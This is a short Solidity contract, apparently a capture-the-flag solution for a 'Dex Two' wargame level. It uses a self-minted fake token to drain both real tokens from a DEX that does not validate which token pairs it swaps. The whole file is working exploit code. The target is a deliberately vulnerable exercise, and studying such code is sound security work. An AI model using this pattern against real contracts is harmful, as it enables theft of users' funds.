//SPDX-License-Identifier: MIT

pragma solidity ^0.8.0;

import {DexTwo, SwappableTokenTwo} from "./Dex2.sol";

import {MaliciouseToken} from "./MaliciouseToken.sol";

contract AttackDex2 {
    MaliciouseToken _mtoken;
    SwappableTokenTwo token1;
    SwappableTokenTwo token2;
    DexTwo dex2;

    constructor(SwappableTokenTwo _token1, SwappableTokenTwo _token2, DexTwo _dex2, MaliciouseToken mtoken) {
        dex2 = _dex2;
        token1 = _token1;
        token2 = _token2;
        _mtoken = mtoken;
    }

    function attack() external {
        //logic
        _mtoken.mint(address(this), 5);
        _mtoken.transfer(address(dex2), 1);

        _mtoken.approve(address(dex2), 5);

        dex2.swap(address(_mtoken), address(token1), 1);
        dex2.swap(address(_mtoken), address(token2), 2);
    }
}
